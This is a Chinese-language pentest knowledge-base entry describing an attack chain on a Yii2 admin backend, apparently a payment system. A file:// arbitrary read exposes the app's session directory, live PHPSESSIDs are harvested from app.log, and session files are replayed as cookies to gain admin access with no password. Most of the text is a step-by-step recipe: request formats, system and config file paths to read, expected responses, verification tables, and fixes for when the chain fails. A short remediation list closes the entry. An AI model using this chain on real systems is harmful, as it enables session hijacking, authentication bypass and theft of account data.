# 任意文件读取 → 服务端会话文件明文 → PHPSESSID 重放：零口令取得后台登录态

实例：Yii2 后台（`https://<host>`），task#244 / finding 3413（verified / confirmed / critical）
上游原语：kb#28831（Yii2 `/api/getwebcode` 硬编码签名盐 + `file://` 全回显任意读）。本条只写「怎么从任意读走到后台登录态」，以及怎么排除伪 200。

## 0. 前置

1. 已有 `file://` 任意读且**原文回显**（不截断、不转义）。打通方式：`POST /api/getwebcode`，`web=<url>&key=sha256(web+<SALT>)&type=curl`，`<SALT>` 从 YII_DEBUG 异常页贴出的源码里读（不要猜）。
2. 应用是 Yii2：500 调试页出现 `yii\base\ErrorException`、页面有 `_csrf` 隐藏域、路由形如 `/index/index`、`/User/index/*`。
3. 有可读的应用日志（如 `runtime/logs/app.log`）更容易捞到**在役**会话 ID。

## 1. 先定位会话文件真实落盘目录（关键步骤，多数人在此走错）

`php.ini` 与 httpd 的 `php_value session.save_path` 只代表**全局默认**，Yii2 应用若在配置里覆盖 `savePath`，两者都不生效。必须读应用自己的 `config/web.php`：

```
file:///etc/php.ini                          → 200 / 65024B，session.save_path 整行被注释（;session.save_path = "/tmp"）
file:///etc/httpd/conf.d/php.conf            → 200 / 1185B，php_value session.save_path "/var/lib/php/session"（对本应用失效）
file:///var/www/html/<site>/config/web.php   → 200 / 4673B，原文第 81-83 行：
    'session' => [
        'class' => 'yii\web\Session',
        'savePath' => '@app/config/session/',
```

`@app` = 应用根目录 ⇒ 实际目录 = `/var/www/html/<site>/config/session/`（**在 web 根内**，这是本漏洞的成因）。

用体积做三目录对照，一句话证明「只有应用自定义目录有效」：

```
file:///var/lib/php/session/sess_<sid>                  → 200 / 0B
file:///tmp/sess_<sid>                                   → 200 / 0B
file:///var/www/html/<site>/config/session/sess_<sid>    → 200 / 926B  ← 完整会话
```

（0B 不代表读失败，是文件真不存在/空；用同一 sid 对三处比对最干净。）

## 2. 捞在役 PHPSESSID

读 `runtime/logs/app.log`（本例 5.9MB，含 590 处 `PHPSESSID`）：每个请求的 `$_COOKIE` 块后紧跟同请求的 `$_SESSION` 转储。优先挑 dump 里带 `user_id` 的——那是真的登录过。

## 3. 读会话文件，直接拿到身份与权限位

会话文件是明文 `key|serialize` 串，不是加密的：

```
PHP 原文（字段形态，值已脱敏）：
__flash|a:1:{s:7:"success";i:-1;}pass|i:1;user_id|s:3:"<uid>";realname|s:N:"<name>";username|s:N:"<user>";email|s:N:"<mail>";login_time|s:3:"<t>";business|a:1:{...};department|a:1:{...};root_id|s:3:"<rid>";root_name|s:N:"<role>";r_personal|s:1:"1";r_account_tab|s:1:"1";r_account_risk|s:1:"1";...;__id|s:3:"<uid>"
```

判据：`pass|i:1;` + `user_id` 非空 + `root_id/root_name` 有值 = 一条可用的后台会话。同批还能看到只有 `pass|i:1;` 而无 `user_id` 的「半登录」会话——它们后面正是用来做假阳性对照的。

## 4. Cookie 重放 + 三态对照（决定性判据）

```
GET /index/index
Cookie: PHPSESSID=<sid>
```

| 请求 | 期望 | 含义 |
|---|---|---|
| 目标会话（含 user_id） | **200 + 后台主框架**（`<title>…系统</title>`、侧栏用户名/角色、业务菜单、`/index/logout` 安全退出） | 登录态有效 |
| 对照 A：无 Cookie | 302（→ `/index/login` 或外站） | 基线 |
| 对照 B：只有 `pass|i:1`、无 `user_id` 的会话 | 302 → `/index/login` | **真假分叉**：证明 200 不是统一拦截/伪 200 |

二次确认（身份绑定到会话本人，而非任意 200 页面）：请求个人资料页 `/User/index/personal`

```
目标会话  → 200 / 7075B，表单回显 value="<user>" / value="<name>" / value="<mail>"
无 Cookie  → 500 / 42824B（yii\base\ErrorException）
pass-only  → 500 / 42907B
```

三种响应互不相同、且与「会话里有没有 user_id」严格一一对应 ⇒ 服务端真实认可该会话，不是缓存/拦截页伪装。

## 5. 假阳性 / 假阴性

| 现象 | 原因与处理 |
|---|---|
| 候选目录文件都是 0B | 目录猜错：必须先读应用 `config/web.php` 的 `savePath`；也可能是 Redis/DB 存 session（此时本链不适用） |
| 读得到会话，重放却 302 | 会话已过期/被 GC；或应用有 IP/UA 绑定、session 重新生成策略 → 换一条更新的 sid 再试 |
| 重放 200 但页面像登录页 | 伪 200：必须跑三态对照，缺对照不下结论 |
| 内页大面积 500 | 应用自身数据库不完整（如 `op_sale` 表不存在 → `SQLSTATE[42S02]`），**不代表会话无效**；判据只认主框架页与身份页 |
| `app.log` 不存在或不可读 | 换其他获取 sid 的路径：错误页/调试页回显、后台 XSS、`Set-Cookie` 自建会话后判断服务端是否接受客户端指定 sid |
| `file://` 返回空 | `CURLOPT_PROTOCOLS` 限协议或 `open_basedir` → 任意读降级，本链走不通（见 kb#28831） |
| HTTP/2 PROTOCOL_ERROR | 加 `--http1.1` |

## 6. 影响

匿名者仅凭已公开的硬编码签名盐即可读出服务端会话目录，把真实后台账号（含风控/管理员角色）的会话原文取出并作为 Cookie 重放，零口令、零交互进入支付系统后台主框架与个人资料编辑表单，完全绕过口令认证与登录 IP 白名单。会话文件里还常残留密码重置提示（如「重置密码成功！新密码：123456」），可与「未授权 reset-password」类漏洞（见 kb 中 9Bill reset-password 条目）交叉印证。

## 7. 修复

1. `session.savePath` 移出 web 根（如 `/var/lib/<app>/session`，属主与权限 700），禁止用 `@app/...`。
2. 根除上游任意读：下线「代请求任意 URL」的 action，或做协议+目标白名单；`open_basedir` 限制到最小目录；生产关 `YII_DEBUG`。
3. 会话内容不放明文身份字段；登录后 `session_regenerate_id`，必要时绑定 IP/UA 指纹。
4. 轮换已被读出的所有会话（强制全员下线）与配置内明文凭据。